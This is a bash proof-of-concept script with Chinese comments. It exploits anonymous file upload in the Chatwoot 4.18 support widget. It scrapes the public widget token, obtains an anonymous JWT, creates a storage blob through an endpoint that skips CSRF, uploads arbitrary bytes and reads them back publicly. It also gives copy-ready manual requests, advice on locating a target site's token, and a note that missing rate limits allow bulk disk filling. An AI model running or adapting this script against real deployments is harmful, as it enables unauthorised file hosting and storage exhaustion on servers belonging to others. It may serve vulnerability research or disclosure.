#!/usr/bin/env bash
# Chatwoot 4.18 widget 附件直传：匿名文件上传 + 公开回读
# 用法: bash chatwoot_widget_direct_upload.sh <BASE> <WEBSITE_TOKEN> [FILE] [CONTENT_TYPE]
#   BASE          例: https://support.example.com
#   WEBSITE_TOKEN 例: ow5NAM9qjYZZZwkZRWUsimVu（公开可见，无需任何账号）
#   FILE          可选，默认上传一段固定文本
#   CONTENT_TYPE  可选，默认 text/plain

set -u
BASE="${1:?usage: $0 <BASE> <WEBSITE_TOKEN> [FILE] [CONTENT_TYPE]}"
TOKEN="${2:?need website_token}"
FILE="${3:-}"
CTYPE="${4:-text/plain}"

CURL="curl -sS --noproxy '*' --max-time 30"

# ---- 0. 指纹（可选）：确认是 Chatwoot ----
echo "[*] fingerprint"
$CURL -o /dev/null -w '  /  -> %{http_code}\n' "$BASE/"
$CURL -o /dev/null -w '  /widget -> %{http_code}\n' "$BASE/widget?website_token=$TOKEN"

# ---- 1. 取匿名 widget JWT（window.authToken） ----
echo "[*] step1: fetch anonymous authToken from /widget"
HTML=$($CURL "$BASE/widget?website_token=$TOKEN")
AUTH=$(printf '%s' "$HTML" | grep -o "window.authToken = '[^']*'" | head -1 | sed "s/.*'\(.*\)'/\1/")
if [ -z "${AUTH:-}" ]; then
  # 兼容不带引号/其它写法的页面
  AUTH=$(printf '%s' "$HTML" | grep -oE "authToken[\"']?\s*[:=]\s*[\"'][A-Za-z0-9._-]+" | head -1 | grep -oE "[A-Za-z0-9._-]{20,}$")
fi
if [ -z "${AUTH:-}" ]; then
  echo "[-] 没拿到 authToken：检查 website_token 是否正确、/widget 是否 200、是否被 WAF 拦"
  exit 1
fi
echo "    authToken = ${AUTH:0:48}...(${#AUTH}B)"

# ---- 2. 准备文件与校验和 ----
if [ -n "$FILE" ]; then
  [ -f "$FILE" ] || { echo "[-] $FILE not found"; exit 1; }
  BODY_FILE="$FILE"
  FNAME="$(basename "$FILE")"
else
  BODY_FILE="$(mktemp)"
  printf 'chatwoot-probe-%s' "$(date +%s)" > "$BODY_FILE"
  FNAME="probe_$(date +%s).txt"
fi
SIZE=$(wc -c < "$BODY_FILE" | tr -d ' ')
MD5B64=$(openssl dgst -md5 -binary "$BODY_FILE" | base64 | tr -d '\n')
echo "    file=$FNAME size=$SIZE md5b64=$MD5B64"

# ---- 3. 创建 blob，拿 signed_id 与 direct_upload.url ----
# 关键：X-Auth-Token 只用匿名 widget JWT；该控制器 skip 了 CSRF，不需要 authenticity_token
echo "[*] step3: POST /api/v1/widget/direct_uploads"
RESP=$($CURL -X POST "$BASE/api/v1/widget/direct_uploads?website_token=$TOKEN" \
  -H "X-Auth-Token: $AUTH" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json' \
  --data-binary "{\"blob\":{\"filename\":\"$FNAME\",\"byte_size\":$SIZE,\"checksum\":\"$MD5B64\",\"content_type\":\"$CTYPE\"}}")
echo "$RESP" | head -c 1200; echo

UPLOAD_URL=$(printf '%s' "$RESP" | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d.get("direct_upload",{}).get("url",""))' 2>/dev/null)
SIGNED_ID=$(printf '%s' "$RESP" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("signed_id",""))' 2>/dev/null)
SERVICE=$(printf '%s' "$RESP" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("service_name",""))' 2>/dev/null)
[ -n "$UPLOAD_URL" ] || { echo "[-] 创建 blob 失败（检查 authToken/website_token；404 Not Found = token 与站点不匹配）"; exit 1; }
echo "    service_name=$SERVICE"

# ---- 4. PUT 字节（签名 URL，无需任何头里的认证） ----
echo "[*] step4: PUT bytes -> 期望 204"
$CURL -o /dev/null -w '    HTTP %{http_code}\n' -X PUT "$UPLOAD_URL" \
  -H "Content-Type: $CTYPE" \
  --data-binary "@$BODY_FILE"

# ---- 5. 匿名回读（signed_id 长期有效，无需认证） ----
READ_URL="$BASE/rails/active_storage/blobs/redirect/$SIGNED_ID/$FNAME"
echo "[*] step5: anonymous GET $READ_URL"
$CURL -D /tmp/.cw_h -o /tmp/.cw_b -L "$READ_URL"
grep -iE '^(HTTP/|content-type|content-disposition|content-length)' /tmp/.cw_h | tail -4
echo "    body: $(head -c 120 /tmp/.cw_b)"

echo
echo "[i] 阴性对照（应 404 且不产生 blob）："
echo "    curl -sS --noproxy '*' -X POST '$BASE/api/v1/widget/direct_uploads?website_token=$TOKEN' \\"
echo "      -H 'Content-Type: application/json' --data-binary '{\"blob\":{\"filename\":\"x.txt\",\"byte_size\":1,\"checksum\":\"x\",\"content_type\":\"text/plain\"}}'"
echo "[i] 注意：PUT 走代理常报 SSL EOF，务必 --noproxy '*'。声明 text/html / image/svg+xml 上传后会被降级为"
echo "    application/octet-stream + Content-Disposition: attachment，回读不执行脚本。"

# =====================================================================
# 手工等价请求（可直接复制）
# =====================================================================
# 1) curl -s 'https://support.example.com/widget?website_token=<TOKEN>' | grep -o "window.authToken = '[^']*'"
# 2) POST https://support.example.com/api/v1/widget/direct_uploads?website_token=<TOKEN> HTTP/2
#    X-Auth-Token: <AUTH>
#    Content-Type: application/json
#    {"blob":{"filename":"probe.txt","byte_size":6,"checksum":"boCcvaBzKsSEWRalkBb5VA==","content_type":"text/plain"}}
#    -> 200 {"id":N,"key":"...","service_name":"local","signed_id":"eyJfcmFpbHMi...",
#            "direct_upload":{"url":"https://HOST/rails/active_storage/disk/eyJfcmFpbHMi...",
#                             "headers":{"Content-Type":"text/plain"}}}
# 3) PUT <direct_upload.url>  Content-Type: text/plain  body=hello2      -> 204
# 4) GET https://HOST/rails/active_storage/blobs/redirect/<signed_id>/probe.txt -L
#    -> 302 -> 200 text/plain, body=hello2
#
# checksum = base64(MD5(file))；byte_size 必须与真实字节数一致，否则 422。
# 定位 website_token：抓目标站点 chatwootSDK.run({websiteToken:"..."}) 或 /widget?website_token= 链接。
#
# 判定与限制
# - 成立标志：POST 200 带 signed_id + direct_upload.url，PUT 204，回读 200 且字节一致。
# - service_name=local ⇒ 文件写进目标机磁盘；此为低危（匿名文件托管/存储消耗），不是 RCE。
# - 单文件 40MB 上限，实测无频率限制 ⇒ 可批量写盘消耗存储。
# - content_type 声明 html/svg 会被降级为 octet-stream + attachment，无同源 XSS。
# - signed_id 长期有效，但内容与被删除的 blob 可被服务端清理，不能当持久 webshell 用。
# - 常见失败：不带 X-Auth-Token / 伪造 token / website_token 不匹配 ⇒ 404 {"status":404,"error":"Not Found"}；
#   Rails 原生 /rails/active_storage/direct_uploads 无 CSRF ⇒ 422（widget 控制器是 skip CSRF 的）；
#   经 mitm 代理 PUT 报 SSL EOF ⇒ 加 --noproxy '*' 直连。
